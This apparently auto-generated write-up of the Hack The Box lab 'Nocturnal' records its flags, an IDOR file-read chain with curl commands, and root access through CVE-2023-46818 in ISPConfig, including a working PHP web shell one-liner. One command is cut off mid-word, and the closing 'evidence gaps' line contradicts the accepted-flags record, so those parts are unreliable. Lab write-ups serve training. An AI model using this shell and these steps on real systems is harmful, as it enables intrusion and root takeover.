# Nocturnal (HTB machine 656)

- **Difficulty** 36 (Easy), Linux
- **Started** 2026-11-26T19:11:24Z, IP `10.129.232.23`
- **ArTeX task** 62
- **User flag** `a5c3f4f3805f2edf5d72951538984273` — accepted
- **Root flag** `5ee4762001859d0e32d3ddce924fb688` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 102 blobs referencing `10.129.232.23`.
- ArTeX task `62`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — view.php takes an arbitrary username and returns that user's uploaded files, allowing any registered user to read amanda's privacy.odt which discloses her temporary password <password omitted>, leading to the admin panel. (finding #118, `IDOR / broken object-level authorization`)
  - **critical** — Internal ISPConfig 3.2.2 on 127.0.0.1:8080 (reachable via SSH tunnel as tobias) is vulnerable to CVE-2023-46818: after login as admin (admin/<password omitted>), admin/language_edit.php writes arbitrary PHP, giving code execution as root and root.txt. (finding #119, `PHP code injection (CVE-2023-46818)`)

## Evidence-backed expansion

### Enumeration

- Asset: http://10.129.232.23 / vhost nocturnal.htb (HTB Nocturnal, Linux, nginx 1.18.0), PHP web app (login/register/dashboard/view/admin). (finding #118)
- Interface: GET /view.php — parameters username (any other account) and file (any filename in that account's upload directory). (finding #118)
- Related interface with the same root cause: the "Available files for download" listing rendered by view.php (discloses filenames of other accounts). (finding #118)
- Affected principals: every registered user (admin, amanda, tobias confirmed) and, by extension, anyone who can self-register. (finding #118)
- Asset: 10.129.232.23 (HTB Nocturnal, Linux), internal interface 127.0.0.1:8080, ISPConfig admin UI (/var/www/ispconfig → /usr/local/ispconfig/interface/web). (finding #119)
- Vulnerable endpoint/parameters: POST /admin/language_edit.php with lang, module, lang_file, records[\] (+ _csrf_id, _csrf_key); sink is the generated .lng PHP language file; shell lands at admin/sh.php. (finding #119)
- Authentication required: ISPConfig admin session. In this engagement admin / <password omitted> (the panel reused tobias' system password); admin.php of the outer Nocturnal app also exposes a code-review/backup surface that aids this chain. (finding #119)
- Version: ISPConfig 3.2.2 (reported/tested; version string not captured verbatim in stored evidence — confirm on target). (finding #119)
- Exposure conditions: bound to loopback only; reachable from any SSH/session foothold via -L/direct-tcpip forwarding. Reached here through the tobias SSH account (<password omitted>). (finding #119)
- Related but distinct: finding #118 (IDOR in view.php?username=) is the entry point that leaked amanda's temp password; different root cause and endpoint — not a duplicate of this report. (finding #119)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #118 (high, `IDOR / broken object-level authorization`) — view.php takes an arbitrary username and returns that user's uploaded files, allowing any registered user to read amanda's privacy.odt which discloses her temporary password <password omitted>, leading to the admin panel.**
- **Enumeration / affected scope:** (1) Asset: http://10.129.232.23 / vhost nocturnal.htb (HTB Nocturnal, Linux, nginx 1.18.0), PHP web app (login/register/dashboard/view/admin). (2) Interface: GET /view.php — parameters username (any other account) and file (any filename in that account's upload directory). (3) Related interface with the same root cause: the "Available files for download" listing rendered by view.php (discloses filenames of other accounts). (4) Affected principals: every registered user (admin, amanda, tobias confirmed) and, by extension, anyone who can self-register.
- **Attack path:** view.php on the Nocturnal web application (http://nocturnal.htb, nginx 1.18.0 / Ubuntu, 10.129.232.23) accepts an arbitrary username parameter and serves whichever file is requested from *that user's* upload directory, without ever comparing it to the authenticated session user. While logged in as the low-privileged, self-registered account hax0r, it was possible to list and download amanda's private document privacy.odt, which contains her temporary password in cleartext (<password omitted>), and that password logged straight into the admin panel.
- **Key reproduction steps:** (1) # 0. Resolve the vhost (no DNS for HTB vhosts in this environment) echo "10.129.232.23 nocturnal.htb" >> /etc/hosts R="--resolve nocturnal.htb:80:10.129.232.23" # 1. Create and authenticate a throwaway low-privileged account curl -sS --noproxy '*' $R -o /dev/null -w 'register=%{http_code}\n' \ -X POST http://nocturnal.htb/register.php \ --data-urlencode "username=hax0r" --data-urlencode "password=<redacted>" curl -sS --noproxy '*' $R -c cj.txt -o /dev/null \ -w 'login=%{http_code} %{redirect_url}\n' \ -X POST http://nocturnal.htb/login.php \ --data-urlencode "username=hax0r" --data-urlencode "password=<redacted>" # -> login=302 http://nocturnal.htb/dashboard.php ; dash=200 # 2. Username oracle: existing vs non-existing account for u in admin tobias amanda michael; do printf '%-8s ' "$u" curl -sS --noproxy '*' $R -b cj.txt --get \ --data-urlencode "username=$u" --data-urlencod
- **Outcome / measured impact:** All figures are from live execution against 10.129.232.23 (proof basis: executed live, not static analysis). Cross-user file read: 1 of 1 targeted non-owned files fully recovered. GET /view.php?username=amanda&file=privacy.odt returned code=200 size=20477 type=application/octet-stream; file identified it as OpenDocument Text; content.xml yielded the plaintext string "Nocturnal has set the following temporary password for you: <password omitted>". The session cookie in use belonged to hax0r, so 1 of 1 requests answered with another tenant's data. Account enumeration: 3 of 3 existing accounts disclosed across 54 name guesses in two wordlists (19 names → admin, tobias; 35 names → amanda); the remaining 51 guesses returned User not found. Oracle: File does not exist ... Available files for download: = account exists; User not found = no such account. Escalation: 1 of 1 low-privileged → admin pivot succeeded. amanda:<redacted> → login.php 302 → dashboard.php; GET /admin.php with amanda's session → 200 (4,506 bytes, <title>Admin Panel</title>, Backup form). Control: the same admin.php with hax0r's session → 302 to login.php (0 bytes). So the leaked credential moved the attacker from a basic uploader account to the admin panel in one step. What the defense did block: all 8 traversal/terminator variants tried in username/file (username=../../../../etc with x.pdf/passwd/hostname; file=../../../../etc/passwd; test.pdf/../../../etc/passwd; ../../../../etc/passwd/test.pdf; URL-encoded %2e%2e%2f… username; %00-suffixed extensions) failed — responses were File does not exist, an empty <ul>, or Invalid file extension, and /etc/passwd content (root:x) was never returned. The read is confined to <uploads>/<username>/, which bounds the issue to other users' uploaded files.

**Finding #119 (critical, `PHP code injection (CVE-2023-46818)`) — Internal ISPConfig 3.2.2 on 127.0.0.1:8080 (reachable via SSH tunnel as tobias) is vulnerable to CVE-2023-46818: after login as admin (admin/<password omitted>), admin/language_edit.php writes arbitrary PHP, giving code execution as root and root.txt.**
- **Enumeration / affected scope:** (1) Asset: 10.129.232.23 (HTB Nocturnal, Linux), internal interface 127.0.0.1:8080, ISPConfig admin UI (/var/www/ispconfig → /usr/local/ispconfig/interface/web). (2) Vulnerable endpoint/parameters: POST /admin/language_edit.php with lang, module, lang_file, records[\] (+ _csrf_id, _csrf_key); sink is the generated .lng PHP language file; shell lands at admin/sh.php. (3) Authentication required: ISPConfig admin session. In this engagement admin / <password omitted> (the panel reused tobias' system password); admin.php of the outer Nocturnal app also exposes a code-review/backup surface that aids this chain. (4) Version: ISPConfig 3.2.2 (reported/tested; version string not captured verbatim in stored evidence — confirm on target). (5) Exposure conditions: bound to loopback only; reachable from any SSH/session foothold via -L/direct-tcpip forwarding. Reached here through the tobias SSH account (<password omitted>). (6) Related but distinct: finding #118 (IDOR in view.php?username=) is the entry point that leaked amanda's temp password; different root cause and endpoint — not a duplicate of this report.
- **Attack path:** The ISPConfig web interface listening only on 127.0.0.1:8080 of 10.129.232.23 (Nocturnal) executes PHP code injected through the records[\] key of admin/language_edit.php (CVE-2023-46818). Because the ISPConfig PHP worker runs as root, a single authenticated POST writes an attacker-controlled PHP web shell that yields a root command channel — used here to read /root/root.txt.
- **Key reproduction steps:** (1) Foothold: SSH to 10.129.232.23:22 as tobias / <password omitted> (paramiko — no ssh binary in the environment). (2) Confirm the local-only panel: on the target run ss -ltnp → LISTEN ... 127.0.0.1:8080; ls -la /var/www shows ispconfig -> /usr/local/ispconfig/interface/web. (3) Tunnel it: open a paramiko direct-tcpip channel to 127.0.0.1:8080 exposed locally on 127.0.0.1:18082 (equivalent to ssh -L 18082:127.0.0.1:8080 tobias@10.129.232.23). Keep HTTP out of the platform proxy (session.trust_env = False / --noproxy '*'). (4) Log in: POST http://127.0.0.1:18082/login/ with username=admin&password=<redacted> → HTTP 200, and the body does not contain Username or Password wrong. (5) Get CSRF: POST /admin/language_edit.php with lang=en&module=help&lang_file=<8 random letters>.lng → HTTP 200; parse _csrf_id and _csrf_key from the returned form. (6) Inject: POST /admin/language_edit.php again with the same fields plus the CSRF pair and (7) Execute: GET /admin/sh.php with header C: base64(<command>); the shell is <?php print('____'); passthru(base64_decode($_SERVER['HTTP_C'])); print('____'); ?> and the command output appears between the ____ markers. (8) Read the flag: command id → uid=0(root) gid=0(root) groups=0(root); command cat /root/root.txt → <hex omitted>.
- **Outcome / measured impact:** 1 of 1 injected records[\] payloads wrote a working PHP web shell (admin/sh.php) — HTTP 200 on the injection POST. 2 of 2 post-exploitation commands executed as root and returned output: id → uid=0(root), cat /root/root.txt → flag. 1 of 1 root-owned target file read (/root/root.txt = <hex omitted>); reach into /root proved, not inferred. What the defenses blocked: nothing. The CSRF tokens (_csrf_id / _csrf_key) were rendered in the form, extracted, and accepted on the injection POST; no WAF, no input length limit, no non-root drop. Two independent live runs produced byte-identical results (GET / -> 200 7284, login -> 200 False 9525, lang_edit -> 200 1122, csrf True True, inject -> 200, id => uid=0(root), root.txt => <hex omitted>, EXIT=0). Proof basis: executed live against 10.129.232.23 (original run + a separate re-run in a second worker context). Not measured: the exact ISPConfig patch level was not read from a target-side version banner; the version is reported as 3.2.2 from the engagement's interface observation (see "Affected scope") and should be re-confirmed before patching.

### Privilege escalation

- **Finding #118 (high) — view.php takes an arbitrary username and returns that user's uploaded files, allowing any registered user to read amanda's privacy.odt which discloses her temporary password <password omitted>, leading to the admin panel.:** view.php on the Nocturnal web application (http://nocturnal.htb, nginx 1.18.0 / Ubuntu, 10.129.232.23) accepts an arbitrary username parameter and serves whichever file is requested from *that user's* upload directory, without ever comparing it to the authenticated session user. While logged in as the low-privileged, self-registered account hax0r, it was possible to list and download amanda's private document privacy.odt, which contains her temporary password in cleartext (<password omitted>), and that password logged straight into the admin panel.
- **Finding #119 (critical) — Internal ISPConfig 3.2.2 on 127.0.0.1:8080 (reachable via SSH tunnel as tobias) is vulnerable to CVE-2023-46818: after login as admin (admin/<password omitted>), admin/language_edit.php writes arbitrary PHP, giving code execution as root and root.txt.:** The ISPConfig web interface listening only on 127.0.0.1:8080 of 10.129.232.23 (Nocturnal) executes PHP code injected through the records[\] key of admin/language_edit.php (CVE-2023-46818). Because the ISPConfig PHP worker runs as root, a single authenticated POST writes an attacker-controlled PHP web shell that yields a root command channel — used here to read /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 656).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=62` has status `done`, completed `2026-11-26T19:21:20.088299+00:00`.
- Findings recorded for this task: 2 (finding IDs #118, #119).

### Source references

- Queue entry: `notes/queue.json` (id 656, slug `nocturnal-656`, state `solved`, retired `true`).
- Task record: `data/tasks/62/` (41 files; task name `HTB Nocturnal (10.129.232.23)`).
- Local ARTEX task DB findings: #118, #119.
- Captured transcripts: `data/transcripts/conv-119.jsonl`, `data/transcripts/conv-120.jsonl`, `data/transcripts/exp62-planner.jsonl`, `data/transcripts/exp62-worker-i800.jsonl`, `data/transcripts/exp62-worker-i806.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 102 blobs referencing `10.129.232.23`.
- Historical ARTEX run log: `.work/logs/box-656.log` (main checkout).

### Evidence gaps

- At least one flag was recorded as `not found` / not accepted in the saved note metadata.
